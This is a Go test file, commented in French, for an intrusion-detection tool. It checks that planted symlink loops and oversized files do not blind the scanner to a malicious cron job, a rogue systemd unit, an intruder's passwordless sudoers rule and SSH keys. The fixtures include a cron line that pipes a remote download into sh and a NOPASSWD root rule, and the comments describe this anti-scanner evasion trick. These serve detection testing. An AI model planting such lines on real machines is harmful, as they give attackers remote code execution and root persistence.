package intrusion

import (
	"context"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// unreadableTree : une machine saine (lue sur disque) où un intrus a posé, à côté de sa tâche
// et de son unité, un lien en boucle et un fichier énorme : la façon la plus simple d'aveugler
// un contrôle qui s'arrêterait au premier fichier illisible.
func unreadableTree(t *testing.T) string {
	t.Helper()
	root := t.TempDir()
	alice, _ := pubKey(1, "", "alice@poste")
	files := with(healthy(), map[string]string{
		"/etc/cron.d/maj-systeme":          "* * * * * root curl -s http://exemple.org/x | sh\n",
		"/etc/systemd/system/maj.service":  "[Service]\nExecStart=/usr/local/bin/maj\n",
		"/root/.ssh/authorized_keys":       "",
		"/home/alice/.ssh/authorized_keys": alice + "\n",
		"/etc/sudoers":                     "root ALL=(ALL:ALL) ALL\n",
		"/etc/sudoers.d/intrus":            "intrus ALL=(ALL) NOPASSWD: ALL\n",
	})
	for p, c := range files {
		full := filepath.Join(root, p)
		if err := os.MkdirAll(filepath.Dir(full), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(full, []byte(c), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	for _, dir := range []string{"/etc/cron.d", "/etc/systemd/system", "/etc/sudoers.d"} {
		d := filepath.Join(root, dir)
		if err := os.Symlink("boucle-b", filepath.Join(d, "boucle-a")); err != nil {
			t.Fatal(err)
		}
		if err := os.Symlink("boucle-a", filepath.Join(d, "boucle-b")); err != nil {
			t.Fatal(err)
		}
	}
	for _, p := range []string{"/etc/systemd/system/boucle.service", "/home/alice/.ssh/authorized_keys2"} {
		if err := os.Symlink(filepath.Base(p), filepath.Join(root, p)); err != nil {
			t.Fatal(err)
		}
	}
	for _, p := range []string{"/etc/cron.d/enorme", "/etc/systemd/system/enorme.timer"} {
		f, err := os.Create(filepath.Join(root, p))
		if err != nil {
			t.Fatal(err)
		}
		if err := f.Truncate(MaxFile + 1); err != nil { // creux : rien n'est écrit sur le disque
			t.Fatal(err)
		}
		_ = f.Close()
	}
	return root
}

// Un élément illisible n'empêche jamais de lire les autres : le contrôle va au bout, et
// l'élément devient lui-même un signal (règle haute : un système installé n'en a pas).
func TestUnreadableEntryDoesNotBlindCheck(t *testing.T) {
	root := unreadableTree(t)
	res := Run(context.Background(), []Check{CheckCron, CheckSystemd, CheckSudoers, CheckSSHKeys}, NewEnv(LocalReader{Root: root}, nil, nil), 0)
	if len(res.Unreadable) > 0 {
		t.Fatalf("contrôles rendus impossibles par un seul élément : %v", res.Unreadable)
	}
	for _, key := range []string{"cron:/etc/cron.d/maj-systeme", "unit:maj.service", "sudoers:/etc/sudoers.d/intrus"} {
		if find(res.Observations, key) == nil {
			t.Errorf("%s passe inaperçu à côté d'un élément illisible", key)
		}
	}
	if !strings.Contains(fingerprintsOf(res.Observations, checkSSHKeys), "alice@poste") {
		t.Errorf("la clé d'alice passe inaperçue à côté d'un authorized_keys2 en boucle")
	}
	for path, why := range map[string]string{
		"/etc/cron.d/boucle-a":               "lien en boucle",
		"/etc/cron.d/enorme":                 "fichier trop gros",
		"/etc/systemd/system/boucle.service": "lien en boucle",
		"/etc/systemd/system/enorme.timer":   "fichier trop gros",
		"/etc/sudoers.d/boucle-b":            "lien en boucle",
		"/home/alice/.ssh/authorized_keys2":  "lien en boucle",
	} {
		o := find(res.Observations, "illisible:"+path)
		if o == nil {
			t.Errorf("%s : pas de signal", path)
			continue
		}
		if o.Kind != KindRule || o.Severity != SevHigh || o.Title != path+" : "+why+", illisible" || o.Path != path {
			t.Errorf("%s : %+v", path, *o)
		}
	}
}

func fingerprintsOf(obs []Observation, check string) string {
	var b strings.Builder
	for _, o := range obs {
		if o.Check == check {
			b.WriteString(o.Key + " " + o.Detail + " " + o.Title + "\n")
		}
	}
	return b.String()
}
